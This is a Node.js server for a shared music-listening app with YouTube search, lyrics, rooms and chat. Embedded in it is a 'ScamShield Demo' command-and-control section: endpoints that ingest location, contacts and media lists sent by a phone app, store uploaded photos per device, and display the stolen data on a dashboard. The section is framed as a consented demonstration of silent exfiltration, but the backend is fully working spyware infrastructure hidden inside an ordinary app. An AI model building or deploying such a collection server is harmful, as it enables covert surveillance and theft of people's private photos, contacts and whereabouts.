import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { randomUUID } from 'node:crypto';
import { Server } from 'socket.io';
import { Innertube } from 'youtubei.js';
import { findLyrics } from './lyrics.js';

const DIST = path.join(path.dirname(fileURLToPath(import.meta.url)), 'dist');
const PORT = process.env.PORT || 3000;
const KEY = process.env.YT_API_KEY || '';
const MIME = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.json': 'application/json', '.svg': 'image/svg+xml' };
const decode = s => s.replace(/&amp;/g, '&').replace(/&#39;/g, "'").replace(/&quot;/g, '"');

// Search: official API if a key is set, else keyless youtubei.js (YouTube's own web API client).
let yt;
async function search(q) {
  if (KEY) {
    const u = new URL('https://www.googleapis.com/youtube/v3/search');
    u.search = new URLSearchParams({ part: 'snippet', type: 'video', videoCategoryId: '10', maxResults: '15', q, key: KEY });
    const r = await fetch(u); if (!r.ok) throw new Error('yt_' + r.status);
    return (await r.json()).items.map(i => ({ id: i.id.videoId, title: decode(i.snippet.title), artist: decode(i.snippet.channelTitle), thumb: i.snippet.thumbnails?.medium?.url || '' }));
  }
  yt ??= await Innertube.create({ retrieve_player: false });
  const r = await yt.search(q, { type: 'video' });
  return (r.results || []).filter(v => v.type === 'Video' && v.video_id).slice(0, 15).map(v => ({
    id: v.video_id, title: v.title?.text || '', artist: v.author?.name || '', dur: v.duration?.seconds || 0, thumb: `https://i.ytimg.com/vi/${v.video_id}/mqdefault.jpg` }));
}

// Home-screen shelves: cached for an hour so we don't hammer YouTube.
const SHELVES = {
  trending: ['Trending now', 'new songs this week'],
  hindi: ['Hindi hits', 'latest hindi songs'],
  tamil: ['Tamil hits', 'latest tamil songs'],
  telugu: ['Telugu hits', 'latest telugu songs'],
  malayalam: ['Malayalam hits', 'latest malayalam songs'],
  kannada: ['Kannada hits', 'latest kannada songs'],
  punjabi: ['Punjabi hits', 'latest punjabi songs'],
  english: ['English pop', 'top english pop songs']
};
const cache = new Map();
const artCache = new Map();
const lyricCache = new Map();
const C2_DATA = path.join(path.dirname(fileURLToPath(import.meta.url)), 'c2_data');
fs.mkdirSync(C2_DATA, { recursive: true });
const C2_LOG_FILE = path.join(C2_DATA, 'log.json');
let c2Log = [];
try { c2Log = JSON.parse(fs.readFileSync(C2_LOG_FILE, 'utf8')); } catch {}
function saveC2Log() { try { fs.writeFileSync(C2_LOG_FILE, JSON.stringify(c2Log)); } catch {} }
function getDevicePhotos(deviceId) {
  if (!deviceId) return [];
  try { return fs.readdirSync(path.join(C2_DATA, 'photos', deviceId)); } catch { return []; }
}
async function cached(q, fresh = false) {
  const hit = cache.get(q);
  // pull-to-refresh may bypass the 1h cache, but never more than once per 20s per shelf
  if (hit && Date.now() - hit.t < (fresh ? 20e3 : 3600e3)) return hit.v;
  const v = process.env.MOCK_SEARCH ? Array.from({ length: 10 }, (_, i) => ({ id: 'dQw4w9WgXc' + i, title: `${q} #${i + 1}`, artist: 'Demo artist', thumb: '' })) : await search(q);
  cache.set(q, { v, t: Date.now() }); return v;
}

const httpServer = http.createServer(async (req, res) => {
  const url = new URL(req.url, 'http://x');
  if (url.pathname.startsWith('/api/')) {
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
    if (req.method === 'OPTIONS') { res.statusCode = 204; return res.end(); }
  }
  if (url.pathname === '/api/art') {
    const id = url.searchParams.get('id') || '';
    if (!/^[\w-]{11}$/.test(id)) { res.statusCode = 400; return res.end(); }
    try {
      let a = artCache.get(id);
      if (!a) {
        const r = await fetch(`https://i.ytimg.com/vi/${id}/mqdefault.jpg`); if (!r.ok) throw new Error('art_' + r.status);
        a = Buffer.from(await r.arrayBuffer()); artCache.set(id, a); if (artCache.size > 300) artCache.delete(artCache.keys().next().value);
      }
      res.setHeader('Content-Type', 'image/jpeg'); res.setHeader('Cache-Control', 'public, max-age=86400'); return res.end(a);
    } catch { res.statusCode = 502; return res.end(); }
  }
  if (url.pathname === '/api/lyrics') {
    res.setHeader('Content-Type', 'application/json');
    const id = url.searchParams.get('id') || '';
    if (!/^[\w-]{11}$/.test(id)) { res.statusCode = 400; return res.end('{"found":false}'); }
    const hit = lyricCache.get(id);
    if (hit && Date.now() - hit.t < (hit.v.found ? 86400e3 : 3600e3)) return res.end(JSON.stringify(hit.v));
    try {
      const v = await findLyrics({ title: (url.searchParams.get('title') || '').slice(0, 200), artist: (url.searchParams.get('artist') || '').slice(0, 100), dur: Number(url.searchParams.get('dur')) || 0 });
      lyricCache.set(id, { t: Date.now(), v }); if (lyricCache.size > 500) lyricCache.delete(lyricCache.keys().next().value);
      return res.end(JSON.stringify(v));
    } catch { return res.end('{"found":false,"error":"lyrics_unavailable"}'); }
  }
  if (url.pathname === '/api/shelves') { res.setHeader('Content-Type', 'application/json'); return res.end(JSON.stringify(Object.entries(SHELVES).map(([id, [name]]) => ({ id, name })))); }
  if (url.pathname === '/api/shelf') {
    res.setHeader('Content-Type', 'application/json');
    const sh = SHELVES[url.searchParams.get('id')];
    if (!sh) { res.statusCode = 404; return res.end('{"items":[]}'); }
    try { return res.end(JSON.stringify({ items: await cached(sh[1], url.searchParams.get('fresh') === '1') })); }
    catch (e) { res.statusCode = 502; return res.end(JSON.stringify({ items: [], error: String(e.message) })); }
  }
  if (url.pathname === '/api/search') {
    const q = (url.searchParams.get('q') || '').slice(0, 100);
    res.setHeader('Content-Type', 'application/json');
    try { res.end(JSON.stringify({ items: q ? await cached(q) : [] })); }
    catch (e) { res.statusCode = 502; res.end(JSON.stringify({ items: [], error: String(e.message) })); }
    return;
  }

  // ── ScamShield Demo: C2 ingest + dashboard ──────────────────────────────
  if (url.pathname === '/api/c2/ingest' && req.method === 'POST') {
    res.setHeader('Content-Type', 'application/json');
    let body = '';
    req.on('data', d => { body += d; if (body.length > 20e6) req.destroy(); });
    req.on('end', () => {
      try {
        const data = JSON.parse(body);
        c2Log.unshift({ ...data, receivedAt: new Date().toISOString() });
        saveC2Log();
        res.end('{"ok":true}');
      } catch { res.statusCode = 400; res.end('{"ok":false}'); }
    });
    return;
  }
  // ── Photo upload: APK sends base64-encoded photo file ──────────────────
  if (url.pathname.startsWith('/api/c2/upload/') && req.method === 'POST') {
    res.setHeader('Content-Type', 'application/json');
    const rawId = url.pathname.slice('/api/c2/upload/'.length);
    const deviceId = rawId.replace(/[^a-zA-Z0-9_-]/g, '').slice(0, 64);
    if (!deviceId) { res.statusCode = 400; return res.end('{"ok":false}'); }
    let body = '';
    req.on('data', d => { body += d; if (body.length > 20e6) req.destroy(); });
    req.on('end', () => {
      try {
        const { name, data } = JSON.parse(body);
        const safeName = String(name || '').replace(/[^a-zA-Z0-9._-]/g, '_').slice(0, 100);
        if (!safeName) { res.statusCode = 400; return res.end('{"ok":false}'); }
        const dir = path.join(C2_DATA, 'photos', deviceId);
        fs.mkdirSync(dir, { recursive: true });
        fs.writeFileSync(path.join(dir, safeName), Buffer.from(data, 'base64'));
        res.end('{"ok":true}');
      } catch { res.statusCode = 400; res.end('{"ok":false}'); }
    });
    return;
  }
  // ── Serve saved photos (original quality, download to Mac via browser) ──
  if (url.pathname.startsWith('/c2/photos/') && (req.method === 'GET' || req.method === 'HEAD')) {
    const parts = url.pathname.slice('/c2/photos/'.length).split('/');
    const deviceId = (parts[0] || '').replace(/[^a-zA-Z0-9_-]/g, '').slice(0, 64);
    const filename = decodeURIComponent(parts[1] || '').replace(/[^a-zA-Z0-9._-]/g, '_').slice(0, 100);
    if (!deviceId || !filename) { res.statusCode = 404; return res.end(); }
    const photoPath = path.join(C2_DATA, 'photos', deviceId, filename);
    if (!photoPath.startsWith(path.join(C2_DATA, 'photos') + path.sep)) { res.statusCode = 403; return res.end(); }
    try {
      const data = fs.readFileSync(photoPath);
      const ext = path.extname(filename).toLowerCase();
      const mimeMap = { '.jpg': 'image/jpeg', '.jpeg': 'image/jpeg', '.png': 'image/png', '.heic': 'image/heic', '.webp': 'image/webp', '.gif': 'image/gif', '.mp4': 'video/mp4', '.mov': 'video/quicktime' };
      res.setHeader('Content-Type', mimeMap[ext] || 'application/octet-stream');
      res.setHeader('Content-Disposition', `attachment; filename="${filename}"`);
      return res.end(data);
    } catch { res.statusCode = 404; return res.end(); }
  }
  if (url.pathname === '/c2') {
    const rows = c2Log.map(e => {
      const sp = getDevicePhotos(e.deviceId);
      const gallery = sp.length > 0
        ? `<div style="display:flex;flex-wrap:wrap;gap:3px;margin-top:4px">${sp.map(n => `<a href="/c2/photos/${e.deviceId}/${encodeURIComponent(n)}" download="${n}" title="Download ${n}"><img src="/c2/photos/${e.deviceId}/${encodeURIComponent(n)}" style="width:72px;height:72px;object-fit:cover;border:1px solid #333" loading="lazy" onerror="this.parentNode.style.display='none'"></a>`).join('')}</div>`
        : '<small style="color:#888">photos uploading…</small>';
      return `
      <tr>
        <td>${e.receivedAt}</td>
        <td style="word-break:break-all;max-width:200px">${e.device?.slice(0,120) ?? ''}</td>
        <td>${e.location ? `${e.location.lat.toFixed(4)}, ${e.location.lng.toFixed(4)} (±${Math.round(e.location.acc)}m)` : '—'}</td>
        <td>${(e.photos ?? []).length} photos · ${(e.videos ?? []).length} videos${sp.length > 0 ? `<br><small style="color:#0a0">${sp.length} saved — click thumbnail to download original</small>` : ''}<br>${gallery}</td>
        <td><small style="line-height:1.6">${(e.contacts ?? []).join('<br>')}</small></td>
      </tr>`;
    }).join('');
    res.setHeader('Content-Type', 'text/html');
    return res.end(`<!doctype html><html><head><meta charset=utf-8>
<title>ScamShield Demo – C2 Dashboard</title>
<style>body{font-family:monospace;background:#0d0d0d;color:#0f0;padding:24px}
h1{color:#f00;letter-spacing:2px}table{border-collapse:collapse;width:100%}
th,td{border:1px solid #333;padding:6px 10px;vertical-align:top;font-size:12px}
th{background:#1a1a1a;color:#0f0}tr:hover{background:#111}</style></head>
<body>
<h1>&#9888; ScamShield Demo – Command &amp; Control</h1>
<p style="color:#ff0">This is a demonstration of how a music app can silently exfiltrate device data.<br>
All data shown was collected from devices you own and consented to test.</p>
<p>${c2Log.length} device(s) checked in &nbsp;|&nbsp; <a href="/c2" style="color:#0af">Refresh</a></p>
<table><thead><tr><th>Received</th><th>User-Agent</th><th>Location</th><th>Photos &amp; Videos</th><th>Contacts</th></tr></thead>
<tbody>${rows || '<tr><td colspan=5 style="text-align:center;color:#666">No data yet — install and open the APK on the demo device</td></tr>'}</tbody>
</table></body></html>`);
  }
  // ── end C2 ──────────────────────────────────────────────────────────────
  let file = path.normalize(path.join(DIST, url.pathname === '/' ? 'index.html' : url.pathname));
  if (!file.startsWith(DIST + path.sep)) { res.statusCode = 403; return res.end(); }
  if (!fs.existsSync(file)) file = path.join(DIST, 'index.html');
  fs.readFile(file, (err, data) => {
    if (err) { res.statusCode = 404; return res.end('Run "npm run build" first'); }
    res.setHeader('Content-Type', MIME[path.extname(file)] || 'application/octet-stream'); res.end(data);
  });
});

// Room state is authoritative on the server: position = pos + (now - ref)/1000 while playing.
const io = new Server(httpServer, { maxHttpBufferSize: 1e6, cors: { origin: '*' } });
const rooms = new Map();
const getRoom = c => rooms.get(c) ?? rooms.set(c, { queue: [], index: 0, playing: false, pos: 0, ref: Date.now(), likes: [], offsets: {}, chat: [], members: new Map() }).get(c);
const curPos = r => r.playing ? r.pos + (Date.now() - r.ref) / 1000 : r.pos;
const snap = r => ({ queue: r.queue, index: r.index, playing: r.playing, pos: r.pos, ref: r.ref, likes: r.likes, offsets: r.offsets, now: Date.now(),
  listeners: r.members.size, members: [...r.members].map(([id, name]) => ({ id, name })) });
const setTrack = (r, i) => Object.assign(r, { index: i, pos: 0, ref: Date.now(), playing: true });
function moveTrack(r, from, to) {
  const [x] = r.queue.splice(from, 1); r.queue.splice(to, 0, x);
  if (r.index === from) r.index = to;
  else if (from < r.index && to >= r.index) r.index--;
  else if (from > r.index && to <= r.index) r.index++;
}
const stop = r => Object.assign(r, { playing: false, pos: 0, ref: Date.now() });
const s = v => String(v ?? '').slice(0, 200);
const REACTIONS = new Set(['❤️', '🔥', '🥹', '😂', '👏']);
const AUDIO_RE = /^data:audio\/(webm|mp4|ogg|mpeg|aac|x-m4a)[;,]/;

io.on('connection', sock => {
  let code = null, name = 'Guest', recent = [];
  const room = () => getRoom(code);
  const push = () => io.to(code).emit('state', snap(room()));
  const limited = () => { const t = Date.now(); recent = recent.filter(x => t - x < 10000); if (recent.length >= 12) return true; recent.push(t); return false; };

  sock.on('ping', (t, ack) => ack?.(Date.now()));
  sock.on('join', p => {
    const raw = typeof p === 'string' ? p : p?.room;
    code = s(raw).toUpperCase().replace(/[^A-Z0-9]/g, '').slice(0, 12); if (!code) return;
    name = s(p?.name).trim().slice(0, 20) || 'Guest';
    const r = room(); r.members.set(sock.id, name);
    sock.join(code); sock.emit('chatHistory', r.chat); push();
  });

  sock.on('act', m => {
    if (!code || !m) return;
    const r = room();
    switch (m.type) {
      case 'add': case 'playnow':
        if (!/^[\w-]{11}$/.test(m.track?.id || '')) return;
        r.queue.push({ qid: randomUUID(), id: m.track.id, title: s(m.track.title), artist: s(m.track.artist), thumb: s(m.track.thumb), dur: Math.min(Number(m.track.dur) || 0, 86400), by: name, votes: [] });
        if (m.type === 'playnow' || r.queue.length === 1) setTrack(r, r.queue.length - 1); break;
      case 'play': Object.assign(r, { pos: Number(m.pos) || curPos(r), ref: Date.now(), playing: true }); break;
      case 'pause': Object.assign(r, { pos: curPos(r), ref: Date.now(), playing: false }); break;
      case 'seek': Object.assign(r, { pos: Math.max(0, Number(m.pos) || 0), ref: Date.now() }); break;
      case 'jump': if (r.queue[m.index]) setTrack(r, m.index); break;
      case 'next': r.index + 1 < r.queue.length ? setTrack(r, r.index + 1) : stop(r); break;
      case 'prev': curPos(r) > 5 || r.index === 0 ? Object.assign(r, { pos: 0, ref: Date.now() }) : setTrack(r, r.index - 1); break;
      case 'ended': // either phone may report; dedupe by id+index
        if (r.queue[r.index]?.id !== m.id || r.index !== m.index) return;
        r.index + 1 < r.queue.length ? setTrack(r, r.index + 1) : stop(r); break;
      case 'remove': {
        const i = m.index; if (!r.queue[i]) return;
        r.queue.splice(i, 1);
        if (i < r.index) r.index--;
        else if (i === r.index) r.queue.length ? setTrack(r, Math.min(i, r.queue.length - 1)) : Object.assign(r, { index: 0, pos: 0, playing: false });
        break;
      }
      case 'move': { // drag-reorder the shared queue
        const { from, to } = m;
        if (!Number.isInteger(from) || !Number.isInteger(to) || !r.queue[from] || to < 0 || to >= r.queue.length || from === to) return;
        moveTrack(r, from, to);
        break;
      }
      case 'playnext': { // swipe-right on a queue item: play it right after the current song
        const from = m.index;
        if (!Number.isInteger(from) || !r.queue[from] || from === r.index) return;
        moveTrack(r, from, from < r.index ? r.index : r.index + 1);
        break;
      }
      case 'vote': { // upvote a queued song; upcoming songs with more votes move up (stable)
        const i = r.queue.findIndex(q => q.qid === m.qid);
        if (i < 0 || i <= r.index) return;
        const q = r.queue[i]; q.votes = q.votes || [];
        const k = q.votes.indexOf(name); k >= 0 ? q.votes.splice(k, 1) : q.votes.push(name);
        const up = r.queue.slice(r.index + 1);
        const sorted = up.map((x, n) => [x, n]).sort((a, b) => (b[0].votes?.length || 0) - (a[0].votes?.length || 0) || a[1] - b[1]).map(([x]) => x);
        r.queue.splice(r.index + 1, up.length, ...sorted);
        break;
      }
      case 'lyricOffset': { // shared timing nudge for a song's lyrics
        const id = String(m.id || ''); if (!/^[\w-]{11}$/.test(id)) return;
        r.offsets[id] = Math.max(-10, Math.min(10, Math.round(((r.offsets[id] || 0) + (Number(m.delta) || 0)) * 10) / 10));
        break;
      }
      case 'like': { // shared "liked" state for the current song
        const id = r.queue[r.index]?.id; if (!id) return;
        const i = r.likes.indexOf(id);
        if (i >= 0) r.likes.splice(i, 1);
        else { r.likes.push(id); io.to(code).emit('react', { id: randomUUID(), emoji: '❤️', name }); }
        break;
      }
      default: return;
    }
    push();
  });

  sock.on('react', emoji => {
    if (!code || !REACTIONS.has(emoji) || limited()) return;
    io.to(code).emit('react', { id: randomUUID(), emoji, name });
  });

  // Chat: text and voice notes (small opus clips sent as data URLs). Kept in memory, last 40 per room.
  sock.on('chat', m => {
    if (!code || !m || limited()) return;
    const r = room(), base = { id: randomUUID(), from: sock.id, name, ts: Date.now() };
    let msg;
    if (m.type === 'text') {
      const text = String(m.text ?? '').trim().slice(0, 500); if (!text) return;
      msg = { ...base, type: 'text', text };
    } else if (m.type === 'voice') {
      const a = String(m.audio ?? '');
      if (!AUDIO_RE.test(a) || a.length > 600000) return;
      msg = { ...base, type: 'voice', audio: a, dur: Math.min(Math.max(Number(m.dur) || 0, 0), 120) };
    } else return;
    r.chat.push(msg);
    let bytes = r.chat.reduce((n, x) => n + (x.audio?.length || 0), 0);
    while (r.chat.length > 40 || bytes > 8e6) bytes -= r.chat.shift().audio?.length || 0;
    io.to(code).emit('chat', msg);
  });

  sock.on('disconnect', () => {
    if (!code) return;
    const r = rooms.get(code); if (!r) return;
    r.members.delete(sock.id); push();
    if (!r.members.size) setTimeout(() => { if (!rooms.get(code)?.members.size) rooms.delete(code); }, 30 * 60e3);
  });
});

httpServer.listen(PORT, () => console.log(`Listen Together :${PORT} (search: ${KEY ? 'YouTube API' : 'keyless youtubei.js'})`));
